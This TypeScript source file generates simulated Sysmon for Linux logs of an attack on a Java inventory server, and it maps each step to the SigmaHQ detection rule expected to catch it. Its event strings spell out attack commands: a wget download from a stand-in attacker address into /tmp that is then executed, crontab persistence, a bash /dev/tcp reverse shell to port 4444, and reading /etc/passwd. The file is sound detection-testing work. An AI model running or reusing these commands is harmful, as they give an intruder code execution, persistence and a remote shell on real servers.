/**
 * Linux server scenario (S15) on the inventory server `app-01`, seen through Sysmon for
 * Linux in its journal:
 *
 * - `java-app-rce`: an attacker at 203.0.113.120 runs commands through a flaw of the Java
 *   inventory service. Its request threads start `/bin/sh -c id`, then a shell that
 *   downloads a script to `/tmp` with wget and runs it. The script installs it in the
 *   service account's crontab to run at reboot and opens a reverse shell to port 4444, in
 *   which the attacker runs `whoami`, `uname -a` and `cat /etc/passwd`.
 *
 * Every process the JVM starts is logged as Sysmon for Linux logs a child of a thread
 * (microsoft/SysmonForLinux#253): `ParentImage` and `ParentCommandLine` are `-`. So
 * SigmaHQ's rule for suspicious children of Java (`proc_creation_lnx_susp_java_children`)
 * does not fire, and is not expected; the rules below read the child itself, its network
 * connection, its file or a parent the bug does not touch (`bash -i`, a process the shell
 * started). `docs/DETECTION.md` explains the gap.
 *
 * Commands are inert: documentation addresses and a script that only sets up persistence.
 * Each line was written against the rule that should catch it (comments below).
 */
import { FACILITY, PRIORITY, type JournalSender } from './journal.js';
import { US_PER_SECOND } from './linux.js';
import {
  APP_ADDRESS,
  appServer,
  CRON_DAEMON,
  SERVICE_ACCOUNT,
  SERVICE_HOME,
} from './linux-server.js';
import { Random } from './prng.js';
import type { ScenarioContext, ScenarioMeta } from './scenarios.js';

const S = US_PER_SECOND;
const ATTACKER = '203.0.113.120';
const PAYLOAD = '/tmp/.inv-cache';
const CRONTAB = '/tmp/.inv-cron';

export const LINUX_SERVER_SCENARIOS: readonly ScenarioMeta[] = [
  {
    id: 'java-app-rce',
    host: 'app-01',
    techniques: ['T1190', 'T1059.004', 'T1105', 'T1053.003', 'T1033'],
    entities: { ips: [ATTACKER], users: [SERVICE_ACCOUNT.user] },
    expected: [
      'proc_creation_lnx_curl_wget_exec_tmp',
      'proc_creation_lnx_wget_download_suspicious_directory',
      'file_event_lnx_wget_download_file_in_tmp_dir',
      'proc_creation_lnx_schedule_task_job_cron',
      'net_connection_lnx_back_connect_shell_dev',
      'net_connection_lnx_susp_malware_callback_port',
      'proc_creation_lnx_susp_interactive_bash',
    ],
  },
];

/** When it starts, in hours after the start of a 3-day run: 11:36 Lima time, day three. */
export const LINUX_SERVER_SCHEDULE_HOURS: Readonly<Record<string, number>> = {
  'java-app-rce': 64.6,
};

function javaAppRce(ctx: ScenarioContext, startUs: number): void {
  const rng = Random.for(ctx.seed, 'scenario:java-app-rce');
  const { journal, sysmon } = appServer(ctx.out('java-app-rce'), ctx.seed, ctx.startMs, 'scenario');
  const { account, cwd } = { account: SERVICE_ACCOUNT, cwd: SERVICE_HOME };
  let pid = 41_200 + rng.int(0, 50);
  const nextPid = () => (pid += rng.int(1, 4));

  // 1. A request thread of the JVM runs `id`. dash execs its only command, so `id` keeps
  //    the thread as its unresolved parent too.
  let t = startUs;
  const probe = sysmon.start(
    t,
    { pid: nextPid(), image: '/usr/bin/dash', commandLine: '/bin/sh -c id', cwd, account },
    { threadId: 2297 },
  );
  t += rng.int(1_000, 3_000);
  sysmon.exec(t, probe, '/usr/bin/id', 'id', { threadId: 2297 });

  // 2. Another request thread downloads a script and runs it.
  //    proc_creation_lnx_curl_wget_exec_tmp: '/wget', '/tmp/' and 'sh -c' in one command line.
  t += rng.int(35, 60) * S;
  const thread = { threadId: 2301 };
  const dropper = sysmon.start(
    t,
    {
      pid: nextPid(),
      image: '/usr/bin/dash',
      commandLine: `/bin/sh -c /usr/bin/wget -q -O ${PAYLOAD} http://${ATTACKER}/k.sh; sh ${PAYLOAD}`,
      cwd,
      account,
    },
    thread,
  );
  //    proc_creation_lnx_wget_download_suspicious_directory: wget, ' -O ' and '/tmp/'.
  t += rng.int(2_000, 6_000);
  const wget = sysmon.start(
    t,
    {
      pid: nextPid(),
      image: '/usr/bin/wget',
      commandLine: `/usr/bin/wget -q -O ${PAYLOAD} http://${ATTACKER}/k.sh`,
      cwd,
      account,
    },
    dropper,
  );
  t += rng.int(20_000, 60_000);
  sysmon.connect(t, wget, {
    sourceIp: APP_ADDRESS,
    sourcePort: rng.int(32_768, 60_999),
    destinationIp: ATTACKER,
    destinationPort: 80,
  });
  //    file_event_lnx_wget_download_file_in_tmp_dir: wget writes into /tmp/.
  t += rng.int(30_000, 120_000);
  sysmon.fileCreate(t, wget, PAYLOAD);

  // 3. The script: persistence in the service account's crontab, then a reverse shell.
  t += rng.int(150_000, 400_000);
  const script = sysmon.exec(t, dropper, '/usr/bin/dash', `sh ${PAYLOAD}`, thread);
  t += rng.int(2_000, 8_000);
  sysmon.fileCreate(t, script, CRONTAB);
  //    proc_creation_lnx_schedule_task_job_cron: crontab with '/tmp/' in its command line.
  t += rng.int(3_000, 9_000);
  const crontabPid = nextPid();
  const crontab = sysmon.start(
    t,
    { pid: crontabPid, image: '/usr/bin/crontab', commandLine: `crontab ${CRONTAB}`, cwd, account },
    script,
  );
  //    file_event_lnx_susp_cron_file_created: the new crontab under /var/spool/cron/crontabs/.
  t += rng.int(2_000, 6_000);
  sysmon.fileCreate(t, crontab, `/var/spool/cron/crontabs/tmp.${rng.hex(6)}`);
  //    lnx_cron_crontab_file_modification: crontab logs REPLACE through syslog (cron service).
  const crontabSender: JournalSender = {
    pid: crontabPid,
    uid: account.uid,
    gid: account.uid,
    comm: 'crontab',
    exe: '/usr/bin/crontab',
    cmdline: `crontab ${CRONTAB}`,
    unit: 'inventario.service',
  };
  t += rng.int(1_000, 4_000);
  journal.syslog(t, {
    identifier: 'crontab',
    pid: crontabPid,
    facility: FACILITY.cron,
    priority: PRIORITY.info,
    message: `(${account.user}) REPLACE (${account.user})`,
    sender: crontabSender,
  });

  //    proc_creation_lnx_bash_interactive_shell: bash with ' -i '.
  t += rng.int(200_000, 600_000);
  const reverse = sysmon.start(
    t,
    {
      pid: nextPid(),
      image: '/usr/bin/bash',
      commandLine: `bash -c bash -i >& /dev/tcp/${ATTACKER}/4444 0>&1`,
      cwd,
      account,
    },
    script,
  );
  //    net_connection_lnx_back_connect_shell_dev: a connection by /bin/bash (here
  //    /usr/bin/bash) to anything but 127.0.0.1 or 0.0.0.0.
  //    net_connection_lnx_susp_malware_callback_port: an outgoing connection to 4444 that is
  //    not to a private range.
  t += rng.int(2_000, 9_000);
  sysmon.connect(t, reverse, {
    sourceIp: APP_ADDRESS,
    sourcePort: rng.int(32_768, 60_999),
    destinationIp: ATTACKER,
    destinationPort: 4444,
  });
  t += rng.int(1_000, 3_000);
  const interactive = sysmon.exec(t, reverse, '/usr/bin/bash', 'bash -i', script);

  // 4. The attacker looks around from the reverse shell.
  //    proc_creation_lnx_susp_interactive_bash: whoami whose parent command line is 'bash -i'.
  for (const [image, commandLine] of [
    ['/usr/bin/whoami', 'whoami'],
    ['/usr/bin/uname', 'uname -a'],
    ['/usr/bin/cat', 'cat /etc/passwd'],
  ] as const) {
    t += rng.int(8, 40) * S;
    sysmon.start(t, { pid: nextPid(), image, commandLine, cwd, account }, interactive);
  }

  // The cron daemon notices the new crontab at its next minute.
  const nextMinute = Math.ceil((t + 1) / (60 * S)) * 60 * S + rng.int(0, 900_000);
  journal.syslog(nextMinute, {
    identifier: 'CRON',
    pid: CRON_DAEMON.pid,
    facility: FACILITY.cron,
    priority: PRIORITY.info,
    message: `(${account.user}) RELOAD (crontabs/${account.user})`,
    sender: CRON_DAEMON,
  });
}

export const LINUX_SERVER_SCENARIO_GENERATORS: Readonly<
  Record<string, (ctx: ScenarioContext, startUs: number) => void>
> = {
  'java-app-rce': javaAppRce,
};
